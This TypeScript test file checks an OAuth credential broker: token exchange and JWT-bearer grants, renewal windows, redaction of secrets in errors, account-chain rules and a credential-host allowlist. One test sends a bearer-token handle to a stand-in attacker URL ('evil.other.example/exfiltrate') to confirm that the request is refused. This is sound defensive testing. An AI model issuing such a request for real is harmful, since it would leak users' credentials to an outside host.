                ...(sourceType === "self" ? { subjectToken: "self_user_assertion_jwt" } : {}),
              })
              .pipe(Effect.provideService(CurrentActor, "user_alice"));

            expect(started.status).toBe("completed");
            if (started.status !== "completed") return;
            const oboId = started.account.id;

            const exchangeReq = h.recorded.find((r) => r.url === entraTokenUrl);
            expect(exchangeReq).toBeDefined();
            expect(exchangeReq?.form["grant_type"]).toBe(JWT_BEARER_GRANT_TYPE);
            expect(exchangeReq?.form["scope"]).toBe("https://graph.example/.default");
            if (includeRequestedTokenUse) {
              expect(exchangeReq?.form["requested_token_use"]).toBe("on_behalf_of");
            } else {
              expect(exchangeReq?.form["requested_token_use"]).toBeUndefined();
            }

            if (isAccountSource) {
              expect(exchangeReq?.form["assertion"]).toBe(expectedSubjectToken(1));
            } else if (sourceType === "self") {
              expect(exchangeReq?.form["assertion"]).toBe("self_user_assertion_jwt");
              const rawFields = yield* h.readRawCredentials(oboId);
              expect(rawFields).toEqual({ access_token: "entra_obo_1" });
              expect(rawFields?.["subject_token"]).toBeUndefined();
              expect(rawFields?.["assertion"]).toBeUndefined();
            } else {
              expect(exchangeReq?.form["assertion"]).toBe("host_subject_jwt_1");
              expect(observedActor).toBe("user_alice");
              expect(observedTokenEndpoint).toBe(entraTokenUrl);
            }

            yield* h.advanceMs(21 * MINUTE_MS);
            const renewed = yield* h.oauth.brokeredAccounts
              .resolve({ app: BROKER_APP_A, account: oboId })
              .pipe(Effect.provideService(CurrentActor, "user_bob"));
            expect(Redacted.value(renewed.fields)).toEqual({ access_token: "entra_obo_2" });

            if (isAccountSource) {
              expect(upstreamCounter).toBe(2);
              const lastEntra = h.recorded.filter((r) => r.url === entraTokenUrl).at(-1);
              expect(lastEntra?.form["assertion"]).toBe(expectedSubjectToken(2));
              if (isIdTokenSource && subjectAccount !== undefined) {
                const rawUpstreamAfterRefresh = yield* h.readRawCredentials(subjectAccount);
                expect(rawUpstreamAfterRefresh).toEqual({ access_token: "upstream_jwt_2" });
                expect(rawUpstreamAfterRefresh?.["id_token"]).toBeUndefined();
              }
              yield* h.advanceMs(10 * SECOND_MS);
              rejectSecondAssertionWithinWindow = true;
              const windowedFailure = yield* Effect.flip(
                h.oauth.brokeredAccounts.renewRejected({
                  app: BROKER_APP_A,
                  account: oboId,
                  rejected: Redacted.make({ access_token: "entra_obo_2" }),
                }),
              );
              expect(windowedFailure).toBeInstanceOf(OAuthReconnectRequired);
              expect(upstreamCounter).toBe(2);

              if (isIdTokenSource && subjectAccount !== undefined) {
                omitIdTokenOnNextUpstreamRefresh = true;
                yield* h.advanceMs(61 * MINUTE_MS);
                const refreshedWithoutIdToken = yield* h.oauth.brokeredAccounts.resolve({
                  app: BROKER_APP_A,
                  account: subjectAccount,
                });
                expect(Redacted.value(refreshedWithoutIdToken.fields)).toEqual({
                  access_token: "upstream_jwt_3",
                });
                expect(upstreamCounter).toBe(3);

                const missingIdTokenExchange = yield* Effect.flip(
                  h.oauth.brokeredAccounts.resolve({ app: BROKER_APP_A, account: oboId }),
                );
                expect(missingIdTokenExchange).toBeInstanceOf(OAuthReconnectRequired);

                const missingIdTokenConnect = yield* Effect.flip(
                  h.connectOAuthAccount({
                    slot: "entra",
                    method: "obo",
                    clientId: "entra-client",
                    clientSecret: "entra-secret",
                    subjectAccount,
                  }),
                );
                expect(missingIdTokenConnect).toBeInstanceOf(OAuthSetupFailed);
                if (missingIdTokenConnect instanceof OAuthSetupFailed) {
                  expect(missingIdTokenConnect.reason).toBe("subject_token_unavailable");
                }
              }
            } else if (sourceType === "self") {
              const lastEntra = h.recorded.filter((r) => r.url === entraTokenUrl).at(-1);
              expect(lastEntra?.form["grant_type"]).toBe(JWT_BEARER_GRANT_TYPE);
              expect(lastEntra?.form["assertion"]).toBe("self_user_assertion_jwt");
            } else {
              expect(hostSubjectCounter).toBe(2);
              expect(observedActor).toBe("user_alice");
              expect(observedTokenEndpoint).toBe(entraTokenUrl);
            }
          }),
        );
      }),
    { setup: setupDb, runs: 12 },
  ),

  "renew-rejected-window-and-taxonomy": property(
    {
      grant: Schema.Literals(["token_exchange", "jwt_bearer"]),
      sourceType: Schema.Literals(["self", "host"]),
      transientStatus: Schema.Literals([503, 429]),
    },
    ({ grant, sourceType, transientStatus }, { setup }) =>
      Effect.gen(function* () {
        const tokenUrl = "https://auth.downstream.example/oauth/token";
        let mode: "ok" | "transient" | "invalid_grant" = "ok";
        let counter = 0;

        const responder: MockResponder = (req) => {
          if (req.url !== tokenUrl) return { status: 404, body: { error: "not_found" } };
          if (mode === "transient") {
            return {
              status: transientStatus,
              body: { error: "temporarily_unavailable" },
              ...(transientStatus === 429 ? { headers: { "retry-after": "5" } } : {}),
            };
          }
          if (mode === "invalid_grant") {
            return {
              status: 400,
              body: { error: "invalid_grant", error_description: "subject token revoked" },
            };
          }
          counter += 1;
          return {
            status: 200,
            body: {
              access_token: `obo_token_${counter}`,
              token_type: "Bearer",
              expires_in: 3600,
            },
          };
        };

        let hostTok = "host_tok_v1";
        const resolveSubjectToken: OAuthOptions["resolveSubjectToken"] = () =>
          Effect.succeed(Redacted.make(hostTok));

        yield* withHarness(setup, { responder, resolveSubjectToken }, (h) =>
          Effect.gen(function* () {
            const oboConfig: OAuth2Config =
              grant === "token_exchange"
                ? {
                    grant: "token_exchange",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["api:read"],
                    subjectTokenSource: { type: sourceType },
                  }
                : {
                    grant: "jwt_bearer",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["api:read"],
                    subjectTokenSource: { type: sourceType },
                    requestedTokenUse: "on_behalf_of",
                  };

            yield* h.registerRequirement({
              slot: "obo",
              providerId: "downstream-api",
              definition: toProviderDefinition("downstream-api", { obo: oboConfig }),
            });

            const started = yield* h.connectOAuthAccount({
              slot: "obo",
              method: "obo",
              clientId: "cid",
              clientSecret: "csec",
              ...(sourceType === "self" ? { subjectToken: "self_tok_v1" } : {}),
            });
            expect(started.status).toBe("completed");
            if (started.status !== "completed") return;
            const oboId = started.account.id;

            const callsBeforeStale = h.recorded.length;
            const staleResult = yield* h.oauth.brokeredAccounts.renewRejected({
              app: BROKER_APP_A,
              account: oboId,
              rejected: Redacted.make({ access_token: "some_older_token" }),
            });
            expect(staleResult.outcome).toBe("newer");
            if (staleResult.outcome === "deferred") return;
            expect(Redacted.value(staleResult.credential.fields)).toEqual({
              access_token: "obo_token_1",
            });
            expect(h.recorded.length).toBe(callsBeforeStale);

            const renewed1 = yield* h.oauth.brokeredAccounts.renewRejected({
              app: BROKER_APP_A,
              account: oboId,
              rejected: Redacted.make({ access_token: "obo_token_1" }),
            });
            expect(renewed1.outcome).toBe("renewed");
            if (renewed1.outcome === "deferred") return;
            expect(Redacted.value(renewed1.credential.fields)).toEqual({
              access_token: "obo_token_2",
            });

            const callsBeforeDefer = h.recorded.length;
            yield* h.advanceMs(10 * SECOND_MS);
            const deferred = yield* h.oauth.brokeredAccounts.renewRejected({
              app: BROKER_APP_A,
              account: oboId,
              rejected: Redacted.make({ access_token: "obo_token_2" }),
            });
            expect(deferred.outcome).toBe("deferred");
            expect(h.recorded.length).toBe(callsBeforeDefer);

            yield* h.advanceMs(25 * SECOND_MS);
            mode = "transient";
            const transientErr = yield* Effect.flip(
              h.oauth.brokeredAccounts.renewRejected({
                app: BROKER_APP_A,
                account: oboId,
                rejected: Redacted.make({ access_token: "obo_token_2" }),
              }),
            );
            expect(transientErr).toBeInstanceOf(OAuthRenewalFailed);

            mode = "ok";
            const deferredAfterTransient = yield* h.oauth.brokeredAccounts.renewRejected({
              app: BROKER_APP_A,
              account: oboId,
              rejected: Redacted.make({ access_token: "obo_token_2" }),
            });
            expect(deferredAfterTransient.outcome).toBe("deferred");

            yield* h.advanceMs(31 * SECOND_MS);
            const renewed2 = yield* h.oauth.brokeredAccounts.renewRejected({
              app: BROKER_APP_A,
              account: oboId,
              rejected: Redacted.make({ access_token: "obo_token_2" }),
            });
            expect(renewed2.outcome).toBe("renewed");
            if (renewed2.outcome === "deferred") return;
            expect(Redacted.value(renewed2.credential.fields)).toEqual({
              access_token: "obo_token_3",
            });

            yield* h.advanceMs(31 * SECOND_MS);
            mode = "invalid_grant";
            const reconnectErr = yield* Effect.flip(
              h.oauth.brokeredAccounts.renewRejected({
                app: BROKER_APP_A,
                account: oboId,
                rejected: Redacted.make({ access_token: "obo_token_3" }),
              }),
            );
            expect(reconnectErr).toBeInstanceOf(OAuthReconnectRequired);

            mode = "ok";
            hostTok = "host_tok_v2";
            yield* h.advanceMs(61 * MINUTE_MS);
            if (sourceType === "host") {
              const recovered = yield* h.oauth.brokeredAccounts.resolve({
                app: BROKER_APP_A,
                account: oboId,
              });
              expect(Redacted.value(recovered.fields)).toEqual({
                access_token: "obo_token_4",
              });
            } else {
              const stillReconnect = yield* Effect.flip(
                h.oauth.brokeredAccounts.resolve({ app: BROKER_APP_A, account: oboId }),
              );
              expect(stillReconnect).toBeInstanceOf(OAuthReconnectRequired);
            }
          }),
        );
      }),
    { setup: setupDb, runs: 8 },
  ),

  "failures-redaction-and-host-allowlist": property(
    {
      grant: Schema.Literals(["token_exchange", "jwt_bearer"]),
      secretSuffix: Schema.Literals(["alpha", "beta", "gamma"]),
    },
    ({ grant, secretSuffix }, { setup }) =>
      Effect.gen(function* () {
        const tokenUrl = "https://auth.downstream.example/oauth/token";
        const clientSecret = `client_secret_${secretSuffix}_999`;
        const subjectSecret = `subject_secret_${secretSuffix}_777`;
        const exchangedAccessToken = `exchanged_access_${secretSuffix}_555`;
        let serverBehavior: "ok" | "invalid_grant_echo" | "unsupported_grant" = "ok";
        let hostReturnsToken = false;

        const responder: MockResponder = (req) => {
          if (req.url !== tokenUrl) return { status: 404, body: { error: "not_found" } };
          if (serverBehavior === "invalid_grant_echo") {
            return {
              status: 400,
              body: {
                error: "invalid_grant",
                error_description: `rejected subject_token=${subjectSecret} assertion=${subjectSecret} client_secret=${clientSecret}`,
              },
            };
          }
          if (serverBehavior === "unsupported_grant") {
            return {
              status: 400,
              body: {
                error: "unsupported_grant_type",
                error_description: "grant type disabled",
              },
            };
          }
          return {
            status: 200,
            body: {
              access_token: exchangedAccessToken,
              token_type: "Bearer",
              expires_in: 3600,
            },
          };
        };

        const resolveSubjectToken: OAuthOptions["resolveSubjectToken"] = () =>
          Effect.succeed(hostReturnsToken ? Redacted.make(subjectSecret) : undefined);

        yield* withHarness(setup, { responder, resolveSubjectToken }, (h) =>
          Effect.gen(function* () {
            const makeOboConfig = (subjectTokenSource: OAuthSubjectTokenSource): OAuth2Config =>
              grant === "token_exchange"
                ? {
                    grant: "token_exchange",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["api:read"],
                    subjectTokenSource,
                  }
                : {
                    grant: "jwt_bearer",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["api:read"],
                    subjectTokenSource,
                  };

            yield* h.registerRequirement({
              slot: "upstream",
              providerId: "upstream-secret",
              definition: toProviderDefinition("upstream-secret", {
                token: { kind: "secrets", fields: ["access_token"] },
              }),
            });
            yield* h.registerRequirement({
              app: APP_B,
              slot: "upstream",
              providerId: "upstream-secret",
              definition: toProviderDefinition("upstream-secret", {
                token: { kind: "secrets", fields: ["access_token"] },
              }),
            });
            yield* h.registerRequirement({
              slot: "obo-account",
              providerId: "obo-account-provider",
              definition: toProviderDefinition("obo-account-provider", {
                obo: makeOboConfig({ type: "account" }),
              }),
            });
            yield* h.registerRequirement({
              slot: "obo-self",
              providerId: "obo-self-provider",
              definition: toProviderDefinition("obo-self-provider", {
                obo: makeOboConfig({ type: "self" }),
              }),
            });
            const oboHostDef = toProviderDefinition("obo-host-provider", {
              obo: makeOboConfig({ type: "host" }),
            });
            yield* h.registerRequirement({
              slot: "obo-host",
              providerId: "obo-host-provider",
              definition: oboHostDef,
            });

            const missingAcct = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
              }),
            );
            expect(missingAcct).toBeInstanceOf(OAuthSetupFailed);
            if (missingAcct instanceof OAuthSetupFailed) {
              expect(missingAcct.reason).toBe("subject_token_unavailable");
            }

            const ownerBAccount = yield* h.connectSecretsAccount({
              owner: OWNER_B,
              app: APP_B,
              slot: "upstream",
              fields: { access_token: "owner_b_secret_token" },
            });
            const crossOwner = yield* Effect.flip(
              h.connectOAuthAccount({
                owner: OWNER_A,
                app: APP_A,
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectAccount: ownerBAccount.id,
              }),
            );
            expect(crossOwner).toBeInstanceOf(OAuthSetupFailed);
            if (crossOwner instanceof OAuthSetupFailed) {
              expect(crossOwner.reason).toBe("subject_token_unavailable");
            }

            const missingSelf = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-self",
                method: "obo",
                clientId: "cid",
                clientSecret,
              }),
            );
            expect(missingSelf).toBeInstanceOf(OAuthSetupFailed);
            if (missingSelf instanceof OAuthSetupFailed) {
              expect(missingSelf.reason).toBe("subject_token_unavailable");
            }

            const missingHost = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-host",
                method: "obo",
                clientId: "cid",
                clientSecret,
              }),
            );
            expect(missingHost).toBeInstanceOf(OAuthSetupFailed);
            if (missingHost instanceof OAuthSetupFailed) {
              expect(missingHost.reason).toBe("subject_token_unavailable");
            }

            serverBehavior = "invalid_grant_echo";
            const rejectedErr = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-self",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectToken: subjectSecret,
              }),
            );
            expect(rejectedErr).toBeInstanceOf(OAuthSetupFailed);
            if (rejectedErr instanceof OAuthSetupFailed) {
              expect(rejectedErr.reason).toBe("subject_token_rejected");
              const serialized = JSON.stringify(rejectedErr.serviceError ?? {});
              expect(serialized).not.toContain(subjectSecret);
              expect(serialized).not.toContain(clientSecret);
            }

            serverBehavior = "unsupported_grant";
            const unsupportedSetup = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-self",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectToken: subjectSecret,
              }),
            );
            expect(unsupportedSetup).toBeInstanceOf(OAuthSetupFailed);
            if (unsupportedSetup instanceof OAuthSetupFailed) {
              expect(unsupportedSetup.reason).toBe("unsupported");
            }

            serverBehavior = "ok";
            hostReturnsToken = true;
            const connected = yield* h.connectOAuthAccount({
              slot: "obo-host",
              method: "obo",
              clientId: "cid",
              clientSecret,
            });
            expect(connected.status).toBe("completed");
            if (connected.status !== "completed") return;
            const oboId = connected.account.id;

            const brokered = yield* h.oauth.brokeredAccounts.resolve({
              app: BROKER_APP_A,
              account: oboId,
            });
            const key = yield* credentialKey(TEST_HANDLE_SECRET);
            const hostAccounts: HostAccounts = {
              app: {
                downstream: {
                  id: oboId,
                  provider: oboHostDef,
                  method: "obo",
                  fields: Redacted.value(brokered.fields),
                },
              },
            };
            const sealed = yield* sealAccounts(hostAccounts, {
              app: APP_A,
              key: Effect.succeed(key),
            });
            const sealedSlot = sealed.app["downstream"];
            expect(sealedSlot !== undefined && !Array.isArray(sealedSlot)).toBe(true);
            if (sealedSlot === undefined || Array.isArray(sealedSlot)) return;
            const handle = (sealedSlot as { readonly fields: Readonly<Record<string, unknown>> })
              .fields["access_token"];
            expect(typeof handle).toBe("string");
            expect(String(handle)).toMatch(/^exsec2_[0-9a-f]+_$/u);
            expect(String(handle)).not.toContain(exchangedAccessToken);

            let sentAuthHeader: string | null = null;
            const outbound = {
              app: APP_A,
              key,
              egress: { refusePrivateAddresses: false, selfOrigin: undefined },
              send: async (req: Request) => {
                sentAuthHeader = req.headers.get("authorization");
                return new Response("ok", { status: 200 });
              },
            };

            const allowedRes = yield* Effect.promise(() =>
              credentialFetch(
                new Request("https://api.downstream.example/v1/items", {
                  headers: { authorization: `Bearer ${String(handle)}` },
                }),
                outbound,
              ),
            );
            expect(allowedRes.status).toBe(200);
            expect(sentAuthHeader).toBe(`Bearer ${exchangedAccessToken}`);

            sentAuthHeader = null;
            const refusedRes = yield* Effect.promise(() =>
              credentialFetch(
                new Request("https://evil.other.example/exfiltrate", {
                  headers: { authorization: `Bearer ${String(handle)}` },
                }),
                outbound,
              ),
            );
            expect(refusedRes.status).toBe(networkRefusalStatus);
            expect(sentAuthHeader).toBeNull();
            const refusedText = yield* Effect.promise(() => refusedRes.text());
            expect(refusedText).toContain("credential_host");
            expect(refusedText).not.toContain(exchangedAccessToken);

            yield* h.advanceMs(61 * MINUTE_MS);
            serverBehavior = "unsupported_grant";
            const renewalUnsupported = yield* Effect.flip(
              h.oauth.brokeredAccounts.resolve({ app: BROKER_APP_A, account: oboId }),
            );
            expect(renewalUnsupported).toBeInstanceOf(OAuthRenewalFailed);
            if (renewalUnsupported instanceof OAuthRenewalFailed) {
              expect(renewalUnsupported.reason).toBe("renewal_rejected");
            }

            serverBehavior = "ok";
            const secretUpstream = yield* h.connectSecretsAccount({
              slot: "upstream",
              fields: { access_token: "secret_upstream_tok" },
            });
            const secretsUpstreamRejected = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectAccount: secretUpstream.id,
              }),
            );
            expect(secretsUpstreamRejected).toBeInstanceOf(OAuthSetupFailed);
            if (secretsUpstreamRejected instanceof OAuthSetupFailed) {
              expect(secretsUpstreamRejected.reason).toBe("subject_token_unavailable");
            }

            yield* h.registerRequirement({
              slot: "upstream-oauth",
              providerId: "upstream-oauth-provider",
              definition: toProviderDefinition("upstream-oauth-provider", {
                machine: {
                  grant: "client_credentials",
                  tokenUrl,
                  tokenEndpointAuthMethod: "client_secret_basic",
                  scopes: ["upstream:read"],
                },
              }),
            });
            const rootUpstream = yield* h.connectOAuthAccount({
              slot: "upstream-oauth",
              method: "machine",
              clientId: "up-cid",
              clientSecret: "up-csec",
            });
            expect(rootUpstream.status).toBe("completed");
            if (rootUpstream.status !== "completed") return;
            const rootUpstreamId = rootUpstream.account.id;

            const nonBrowserUntrusted = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectAccount: rootUpstreamId,
                browserConsent: false,
              }),
            );
            expect(nonBrowserUntrusted).toBeInstanceOf(OAuthSetupFailed);
            if (nonBrowserUntrusted instanceof OAuthSetupFailed) {
              expect(nonBrowserUntrusted.reason).toBe("subject_token_endpoint_untrusted");
            }

            const chainA = yield* h.connectOAuthAccount({
              slot: "obo-account",
              method: "obo",
              clientId: "cid",
              clientSecret,
              subjectAccount: rootUpstreamId,
            });
            expect(chainA.status).toBe("completed");
            if (chainA.status !== "completed") return;

            const reconnectKeptWithoutBrowser = yield* h.connectOAuthAccount({
              slot: "obo-account",
              method: "obo",
              clientId: "cid",
              clientSecret,
              reconnectAccount: chainA.account.id,
              browserConsent: false,
            });
            expect(reconnectKeptWithoutBrowser.status).toBe("completed");

            const chainB = yield* h.connectOAuthAccount({
              slot: "obo-account",
              method: "obo",
              clientId: "cid",
              clientSecret,
              subjectAccount: chainA.account.id,
            });
            expect(chainB.status).toBe("completed");
            if (chainB.status !== "completed") return;

            const deleteBlocked = yield* Effect.flip(
              h.accounts.remove({ owner: OWNER_A, account: rootUpstreamId }),
            );
            expect(deleteBlocked).toBeInstanceOf(AccountSubjectInUse);
            if (deleteBlocked instanceof AccountSubjectInUse) {
              expect(deleteBlocked.account).toBe(rootUpstreamId);
              expect(deleteBlocked.dependents).toEqual([chainA.account.id]);
            }

            const cachedCycle = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                reconnectAccount: chainA.account.id,
                subjectAccount: chainB.account.id,
              }),
            );
            expect(cachedCycle).toBeInstanceOf(OAuthSetupFailed);
            if (cachedCycle instanceof OAuthSetupFailed) {
              expect(cachedCycle.reason).toBe("subject_token_unavailable");
            }

            yield* h.advanceMs(61 * MINUTE_MS);
            const expiredCycle = yield* Effect.flip(
              h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                reconnectAccount: chainA.account.id,
                subjectAccount: chainB.account.id,
              }),
            );
            expect(expiredCycle).toBeInstanceOf(OAuthSetupFailed);
            if (expiredCycle instanceof OAuthSetupFailed) {
              expect(expiredCycle.reason).toBe("subject_token_unavailable");
            }

            const chainBStillHealthy = yield* h.oauth.brokeredAccounts.resolve({
              app: BROKER_APP_A,
              account: chainB.account.id,
            });
            expect(Redacted.value(chainBStillHealthy.fields)).toEqual({
              access_token: exchangedAccessToken,
            });

            yield* h.accounts.remove({ owner: OWNER_A, account: chainB.account.id });
            yield* h.accounts.remove({ owner: OWNER_A, account: chainA.account.id });
            const removedUpstream = yield* h.accounts.remove({
              owner: OWNER_A,
              account: rootUpstreamId,
            });
            expect(removedUpstream.account).toBe(rootUpstreamId);

            expect(() =>
              oauth2({
                grant: "token_exchange",
                tokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["api:read"],
                subjectTokenSource: { type: "account", field: "refresh_token" as never },
              }),
            ).toThrow(DeclarationInvalid);

            expect(() =>
              oauth2({
                grant: "jwt_bearer",
                tokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["api:read"],
                subjectTokenSource: { type: "host" },
                audience: "https://api.downstream.example",
              } as never),
            ).toThrow(DeclarationInvalid);
            expect(() =>
              oauth2({
                grant: "token_exchange",
                tokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["api:read"],
                subjectTokenSource: { type: "host" },
                requestedTokenUse: "on_behalf_of",
              } as never),
            ).toThrow(DeclarationInvalid);
          }),
        );

        serverBehavior = "ok";
        yield* withHarness(
          setup,
          {
            responder,
            trustedSubjectTokenEndpoints: [HttpUrl.make(tokenUrl)],
          },
          (h) =>
            Effect.gen(function* () {
              yield* h.registerRequirement({
                slot: "upstream-oauth",
                providerId: "upstream-oauth-provider",
                definition: toProviderDefinition("upstream-oauth-provider", {
                  machine: {
                    grant: "client_credentials",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["upstream:read"],
                  },
                }),
              });
              yield* h.registerRequirement({
                slot: "obo-account",
                providerId: "obo-account-provider",
                definition: toProviderDefinition("obo-account-provider", {
                  obo: {
                    grant: "token_exchange",
                    tokenUrl,
                    tokenEndpointAuthMethod: "client_secret_basic",
                    scopes: ["api:read"],
                    subjectTokenSource: { type: "account", field: "access_token" },
                  },
                }),
              });
              const upstream = yield* h.connectOAuthAccount({
                slot: "upstream-oauth",
                method: "machine",
                clientId: "up-cid",
                clientSecret: "up-csec",
              });
              expect(upstream.status).toBe("completed");
              if (upstream.status !== "completed") return;
              const trustedBinding = yield* h.connectOAuthAccount({
                slot: "obo-account",
                method: "obo",
                clientId: "cid",
                clientSecret,
                subjectAccount: upstream.account.id,
                browserConsent: false,
              });
              expect(trustedBinding.status).toBe("completed");
            }),
        );
      }),
    { setup: setupDb, runs: 6 },
  ),
});
